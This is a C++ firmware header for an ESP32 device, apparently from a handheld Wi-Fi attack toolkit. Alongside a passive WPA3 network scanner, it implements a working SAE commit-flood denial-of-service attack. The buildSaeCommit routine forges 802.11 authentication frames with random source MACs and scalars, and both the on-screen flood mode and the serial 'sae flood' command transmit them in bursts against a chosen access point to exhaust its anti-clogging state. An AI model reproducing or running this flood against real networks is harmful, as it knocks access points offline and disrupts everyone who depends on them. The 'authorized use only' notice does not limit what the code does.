#pragma once
// WPA3 / SAE toolkit - faithful port of V1 src/wifi_sae.h (sae::menu).
//  Landing screen is the V1 3-item sub-menu "WPA3 / SAE":
//    0 "WPA3 checker"      - passive VIEW-ONLY list: scan + filter WPA3 /
//                           WPA2+WPA3 transition APs, ;/. scroll a top window,
//                           no selection cursor, no ENTER action, BACK -> sub-menu.
//    1 "SAE commit flood"  - active: PICK a WPA3 AP (clamped selection, no wrap),
//                           ENTER launches the SAE commit flood (auth algo 3, seq 1)
//                           with random source MACs + random commit scalars to
//                           exhaust its SAE anti-clogging state. A management-frame
//                           DoS, same family as the deauther - NOT RF jamming.
//    2 "About"             - 3-line authorized-use notice (color 0x5AEB).
//    Authorized use only.
// Relies on the shared ieee80211_raw_frame_sanity_check bypass + esp_wifi_80211_tx.
// The V1 serial-console twin ("sae check" / "sae flood <bssid> <ch>") is mirrored
// below via Module::onSerial(): the Kernel routes any unrecognised serial line to
// the running module, which is the V2 equivalent of V1's sae::console dispatch.
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <cstring>
#include <cstdio>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/wifi_raw.h"   // ieee80211_raw_frame_sanity_check (shared)
#include "../../core/theme.h"
#include "../../core/layout.h"
#include "../../core/wifi_bands.h" // dual-band support (ensureDualBand, no-op off EVIL_DUALBAND)

namespace evil {

class Wpa3SaeModule : public Module {
 public:
  const char* name() const override { return "WPA3 SAE"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 20; }

  bool enter(Context& ctx) override {
    (void)ctx;
    radio().acquire(Radio::WIFI);
    WiFi.mode(WIFI_STA); WiFi.disconnect();
    bands::ensureDualBand();   // dual-band scan so 5GHz WPA3 APs appear (no-op elsewhere)
    state_ = MENU; menuSel_ = 0; dirty_ = true;
    n_ = 0; sel_ = 0; top_ = 0;
    flooding_ = false; sent_ = 0;
    return true;
  }

  Tick loop(Context& ctx) override {
    switch (state_) {
      case MENU: {
        // V1 sae::menu: ;/. wrap over 3 items, ENTER opens, BACK exits feature.
        switch (ctx.nav) {
          case Nav::BACK:   return Tick::DONE;
          case Nav::UP:     menuSel_ = (menuSel_ + 2) % 3; dirty_ = true; break;
          case Nav::DOWN:   menuSel_ = (menuSel_ + 1) % 3; dirty_ = true; break;
          case Nav::SELECT:
            if (menuSel_ == 0) {              // WPA3 checker (passive)
              scan(ctx); top_ = 0; state_ = CHECK; dirty_ = true;
            } else if (menuSel_ == 1) {       // SAE commit flood (picker)
              scan(ctx);
              if (n_ <= 0) {                  // V1 flood_menu: message + 1.5s auto-return
                Display& d = ctx.display; d.clear(theme().menuBg);
                d.setText(color::Orange, theme().menuBg, lay::title(d));
                d.text(lay::px(d, 6), lay::px(d, 50), "No WPA3 AP found"); d.flush();
                delay(1500);
                dirty_ = true;                // stays in MENU
              } else {
                sel_ = 0; top_ = 0; state_ = PICK; dirty_ = true;
              }
            } else {                          // About
              state_ = ABOUT; dirty_ = true;
            }
            break;
          default: break;
        }
        // Guard by state: a SELECT above may have switched to CHECK/PICK/ABOUT with dirty_=true;
        // without this guard the MENU redraw ran and ate dirty_, so the new screen never drew
        // (user: "checker scans then shows nothing / returns to menu"). The next frame draws the new state.
        if (state_ == MENU && dirty_) { drawMenu(ctx); dirty_ = false; }
        return Tick::CONTINUE;
      }

      case CHECK: {
        // V1 check_menu: passive, VIEW-ONLY. ;/. scroll a top window, no ENTER,
        // BACK returns to the sub-menu.
        switch (ctx.nav) {
          case Nav::BACK:  state_ = MENU; dirty_ = true; break;
          case Nav::UP:    if (top_ > 0) { top_--; dirty_ = true; } break;
          case Nav::DOWN:  if (top_ + 1 < n_) { top_++; dirty_ = true; } break;
          default: break;
        }
        if (state_ == CHECK && dirty_) { drawCheck(ctx); dirty_ = false; }   // guard: BACK here switches to MENU; let the next frame draw the menu, not the check list
        return Tick::CONTINUE;
      }

      case PICK: {
        // V1 flood_menu picker: clamped selection (NO wrap) + top window, ENTER
        // launches the flood, BACK returns to the sub-menu.
        switch (ctx.nav) {
          case Nav::BACK:  state_ = MENU; dirty_ = true; break;
          case Nav::UP:    if (sel_ > 0) { sel_--; if (sel_ < top_) top_ = sel_; dirty_ = true; } break;
          case Nav::DOWN:  if (sel_ < n_ - 1) { sel_++; if (sel_ >= top_ + VIS) top_ = sel_ - VIS + 1; dirty_ = true; } break;
          case Nav::SELECT:
            WiFi.mode(WIFI_STA); WiFi.disconnect();
            bands::ensureDualBand();   // accept the target AP's 5GHz channel (no-op elsewhere)
            esp_wifi_set_channel(chan_[sel_], WIFI_SECOND_CHAN_NONE);
            state_ = FLOOD; flooding_ = false; sent_ = 0; dirty_ = true;
            break;
          default: break;
        }
        if (state_ == PICK && dirty_) { drawPick(ctx); dirty_ = false; }   // guard: SELECT->FLOOD / BACK->MENU draw on the next frame
        return Tick::CONTINUE;
      }

      case ABOUT: {
        // V1 About: ENTER or BACK returns to the sub-menu.
        if (ctx.nav == Nav::SELECT || ctx.nav == Nav::BACK) { state_ = MENU; dirty_ = true; }
        if (state_ == ABOUT && dirty_) { drawAbout(ctx); dirty_ = false; }   // guard: BACK/SELECT -> MENU draws on the next frame
        return Tick::CONTINUE;
      }

      case FLOOD:
      default: break;
    }
    // FLOOD: V1 flood() - ENTER toggles, BACK returns to the sub-menu.
    if (ctx.nav == Nav::BACK) { flooding_ = false; state_ = MENU; dirty_ = true; drawMenu(ctx); dirty_ = false; return Tick::CONTINUE; }
    if (ctx.nav == Nav::SELECT) { flooding_ = !flooding_; dirty_ = true; }
    if (flooding_) {
      uint8_t frame[160];
      for (int b = 0; b < 8; ++b) {
        for (int i = 1; i < 6; ++i) src_[i] = (uint8_t)esp_random();   // random SA per commit
        int flen = buildSaeCommit(frame, bssid_[sel_], src_);
        esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false); ++sent_;
      }
      if (millis() - lastDraw_ > 300) { dirty_ = true; }
    }
    if (dirty_) { drawFlood(ctx); dirty_ = false; lastDraw_ = millis(); }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; flooding_ = false; radio().release(); }

  // V1 serial-console twin (sae::console): the Kernel hands us any serial line it
  // did not consume as a global command while this module runs. We mirror V1's
  // dispatch byte-for-byte - "sae check" dumps a scan, "sae flood <bssid> <ch>"
  // fires a 5s SAE commit burst - and reuse the same buildSaeCommit()/authLabel()
  // routines the on-screen flood/check paths use. Serial output only, exactly like
  // V1 (no LED/display cue - V1's console path drives neither).
  bool onSerial(const char* line) override {
    if (!line) return false;
    String a(line); a.trim();
    // Only the 'sae' console family is ours; let everything else fall through.
    if (!(a == "sae" || a.startsWith("sae "))) return false;
    // V1 dispatcher: bare "sae" -> "help"; otherwise the text after "sae ".
    String rest = a.length() > 3 ? a.substring(4) : String("help");
    rest.trim();
    // V1 sae::console(rest):
    int sp = rest.indexOf(' ');
    String sub = sp < 0 ? rest : rest.substring(0, sp);
    String arg = sp < 0 ? String("") : rest.substring(sp + 1); arg.trim();
    if (sub == "" || sub == "help") {
      Serial.println(F("sae check | sae flood <bssid> <ch>"));
      return true;
    }
    if (sub == "check") {
      int nap = WiFi.scanNetworks(false, true);
      Serial.printf("%d APs:\n", nap);
      for (int i = 0; i < nap; i++) {
        int am = WiFi.encryptionType(i);
        Serial.printf("  %-20s %-7s c%d %ddBm\n", WiFi.SSID(i).c_str(),
                      authLabel(am), WiFi.channel(i), WiFi.RSSI(i));
      }
      WiFi.scanDelete();
      return true;
    }
    if (sub == "flood") {
      int sp2 = arg.indexOf(' ');
      if (sp2 < 0) { Serial.println(F("usage: sae flood <bssid> <ch>")); return true; }
      String bs = arg.substring(0, sp2);
      uint8_t ch = (uint8_t)arg.substring(sp2 + 1).toInt(); if (!ch) ch = 1;
      int b[6];
      if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x",
                 &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) != 6) {
        Serial.println(F("bad bssid")); return true;
      }
      uint8_t bssid[6]; for (int i = 0; i < 6; i++) bssid[i] = (uint8_t)b[i];
      WiFi.mode(WIFI_STA); WiFi.disconnect();
      bands::ensureDualBand();   // accept a 5GHz <ch> arg (no-op elsewhere)
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      uint8_t frame[160], src[6] = {0x02, 0, 0, 0, 0, 0};
      uint32_t t0 = millis(), sent = 0;
      while (millis() - t0 < 5000) {
        for (int k = 0; k < 8; k++) {
          for (int i = 1; i < 6; i++) src[i] = (uint8_t)esp_random();
          int fl = buildSaeCommit(frame, bssid, src);
          esp_wifi_80211_tx(WIFI_IF_STA, frame, fl, false); sent++;
        }
        delay(4);
      }
      Serial.printf("sae flood: %lu commits on ch%d\n", (unsigned long)sent, ch);
      return true;
    }
    Serial.println(F("unknown; try 'sae help'"));
    return true;
  }

 private:
  enum St { MENU, CHECK, PICK, FLOOD, ABOUT };
  static constexpr int kMax = 64, VIS = 6, HEADER_Y = 18, ROW_H = 17;
  static constexpr Color BAR_BG = 0x0841;   // V1 top-bar background
  static constexpr Color ABOUT_FG = 0x5AEB; // V1 About text color

  // V1 authmode_label: short label per beacon auth mode.
  static const char* authLabel(int m) {
    switch (m) {
      case WIFI_AUTH_OPEN:            return "OPEN";
      case WIFI_AUTH_WEP:             return "WEP";
      case WIFI_AUTH_WPA_PSK:         return "WPA";
      case WIFI_AUTH_WPA2_PSK:        return "WPA2";
      case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/2";
      case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-E";
      case WIFI_AUTH_WPA3_PSK:        return "WPA3";
      case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/3";
      default:                        return "?";
    }
  }

  // V1 build_sae_commit: auth frame, algo 3 (SAE), seq 1 (commit), group 19
  // (ECP P-256), random 32-byte scalar + 64-byte element.
  static int buildSaeCommit(uint8_t* buf, const uint8_t* bssid, const uint8_t* src) {
    int n = 0;
    buf[n++] = 0xb0; buf[n++] = 0x00;                 // FC: auth
    buf[n++] = 0x3a; buf[n++] = 0x01;                 // duration
    memcpy(buf + n, bssid, 6); n += 6;                // DA = AP
    memcpy(buf + n, src, 6);   n += 6;                // SA = random
    memcpy(buf + n, bssid, 6); n += 6;                // BSSID = AP
    buf[n++] = 0x00; buf[n++] = 0x00;                 // seq ctrl
    buf[n++] = 0x03; buf[n++] = 0x00;                 // auth algorithm = 3 (SAE)
    buf[n++] = 0x01; buf[n++] = 0x00;                 // auth seq = 1 (commit)
    buf[n++] = 0x00; buf[n++] = 0x00;                 // status = 0
    buf[n++] = 0x13; buf[n++] = 0x00;                 // group id = 19 (ECP P-256)
    for (int i = 0; i < 32; ++i) buf[n++] = (uint8_t)esp_random();   // scalar
    for (int i = 0; i < 64; ++i) buf[n++] = (uint8_t)esp_random();   // element
    return n;
  }

  // V1 scan path shared by check_menu/flood_menu: "Scanning APs..." then
  // WiFi.scanNetworks(false, true) (hidden SSIDs included), keep ONLY WPA3 /
  // WPA2+WPA3 transition APs.
  void scan(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    d.setText(color::Yellow, theme().menuBg, lay::title(d)); d.text(lay::px(d, 6), lay::px(d, 40), "Scanning APs..."); d.flush();
    int nap = WiFi.scanNetworks(false, true); n_ = 0;
    for (int i = 0; i < nap && n_ < kMax; ++i) {
      wifi_auth_mode_t a = WiFi.encryptionType(i);
      if (a == WIFI_AUTH_WPA3_PSK || a == WIFI_AUTH_WPA2_WPA3_PSK) {
        ssid_[n_] = WiFi.SSID(i); rssi_[n_] = WiFi.RSSI(i); chan_[n_] = (uint8_t)WiFi.channel(i);
        auth_[n_] = (uint8_t)a;
        const uint8_t* b = WiFi.BSSID(i);
        if (b) memcpy(bssid_[n_], b, 6); else memset(bssid_[n_], 0, 6);
        ++n_;
      }
    }
    WiFi.scanDelete();
  }

  // V1 top bar: dark bar (h=14) + green separator HLine at y=14, size 1.5 green
  // header on the bar at (6,0).
  void topBar(Display& d, const char* title) {
    d.fillRect(0, 0, d.width(), lay::px(d, 14), BAR_BG);
    d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Green);
    d.setText(color::Green, BAR_BG, lay::title(d)); d.text(lay::px(d, 6), 0, title);
  }

  // V1 sae::menu sub-menu.
  void drawMenu(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    topBar(d, "WPA3 / SAE");
    static const char* items[3] = { "WPA3 checker", "SAE commit flood", "About" };
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    const int rh = d.fontHeight() + lay::px(d, 8);   // title 12 + 8 = 20 on Cardputer
    for (int i = 0; i < 3; ++i) {
      int y = lay::px(d, 24) + i * rh;
      if (i == menuSel_) {
        d.fillRect(0, y - lay::px(d, 1), d.width(), lay::px(d, 18), theme().menuSelBg);
        d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d));
      } else {
        d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
      }
      d.text(lay::px(d, 8), y, items[i]);
    }
    d.flush();
  }

  // V1 check_menu: passive list, green rows (SSID + authmode + channel), footer.
  void drawCheck(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    char hd[24]; snprintf(hd, sizeof hd, "WPA3 APs  %d", n_);
    topBar(d, hd);
    if (n_ <= 0) {
      d.setText(color::Orange, theme().menuBg, lay::title(d)); d.text(lay::px(d, 6), lay::px(d, 40), "No WPA3 AP found");
    } else {
      d.setText(color::Green, theme().menuBg, lay::title(d));
      const int rh = d.fontHeight() + lay::px(d, 5);   // title 12 + 5 = 17 (ROW_H) on Cardputer
      for (int i = 0; i < VIS && top_ + i < n_; ++i) {
        int idx = top_ + i, y = lay::px(d, HEADER_Y) + i * rh;
        d.setText(color::Green, theme().menuBg, lay::title(d));
        char l[40]; snprintf(l, sizeof l, "%-13.13s %s c%d", ssid_[idx].c_str(), authLabel(auth_[idx]), chan_[idx]);
        d.text(lay::px(d, 6), y + lay::px(d, 1), l);
      }
    }
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::body(d)); d.text(lay::px(d, 6), d.height() - lay::px(d, 13), ";/. scroll  BACK exit");
    d.flush();
  }

  // V1 flood_menu picker: selectable list, green rows + highlighted selection.
  void drawPick(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    topBar(d, "SAE: pick WPA3 AP");
    d.setText(color::Green, theme().menuBg, lay::title(d));
    const int rh = d.fontHeight() + lay::px(d, 5);   // title 12 + 5 = 17 (ROW_H) on Cardputer
    for (int i = 0; i < VIS && top_ + i < n_; ++i) {
      int idx = top_ + i, y = lay::px(d, HEADER_Y) + i * rh;
      if (idx == sel_) {
        d.fillRect(0, y, d.width(), rh, theme().menuSelBg);
        d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d));
      } else {
        d.setText(color::Green, theme().menuBg, lay::title(d));
      }
      char l[40]; snprintf(l, sizeof l, "%-12.12s %s c%d", ssid_[idx].c_str(), authLabel(auth_[idx]), chan_[idx]);
      d.text(lay::px(d, 6), y + lay::px(d, 1), l);
    }
    d.flush();
  }

  // V1 About: 3-line notice, size 1.5, color 0x5AEB.
  void drawAbout(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    d.setText(ABOUT_FG, theme().menuBg, lay::title(d));
    d.text(lay::px(d, 6), lay::px(d, 30), "Checker: passive");
    d.text(lay::px(d, 6), lay::px(d, 54), "Flood: SAE commit DoS");
    d.text(lay::px(d, 6), lay::px(d, 78), "authorized use only");
    d.flush();
  }

  // V1 sae_draw: top bar, target line, running state, commit counter, footer.
  void drawFlood(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    topBar(d, "SAE Flood");
    d.setText(color::White, theme().menuBg, lay::title(d));
    char t[28]; snprintf(t, sizeof t, "%.*s c%d", lay::fit(18, d.width() / 6 - 4), ssid_[sel_].c_str(), chan_[sel_]);
    d.text(lay::px(d, 6), lay::px(d, 24), t);
    d.setText(flooding_ ? color::Red : theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    d.text(lay::px(d, 6), lay::px(d, 52), flooding_ ? "[ FLOODING ]" : "[ stopped ]");
    d.setText(color::Green, theme().menuBg, lay::title(d));
    char c[28]; snprintf(c, sizeof c, "commits: %lu", (unsigned long)sent_); d.text(lay::px(d, 6), lay::px(d, 76), c);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::body(d));
    d.text(lay::px(d, 6), d.height() - lay::px(d, 13), "ENTER start/stop  BACK exit");
    d.flush();
  }

  St   state_ = MENU;
  int  menuSel_ = 0;
  int  n_ = 0, sel_ = 0, top_ = 0; bool dirty_ = true;
  bool flooding_ = false; uint32_t sent_ = 0, lastDraw_ = 0;
  uint8_t src_[6] = {0x02, 0, 0, 0, 0, 0};
  String  ssid_[kMax]; int32_t rssi_[kMax]; uint8_t chan_[kMax]; uint8_t auth_[kMax]; uint8_t bssid_[kMax][6];
};

}  // namespace evil
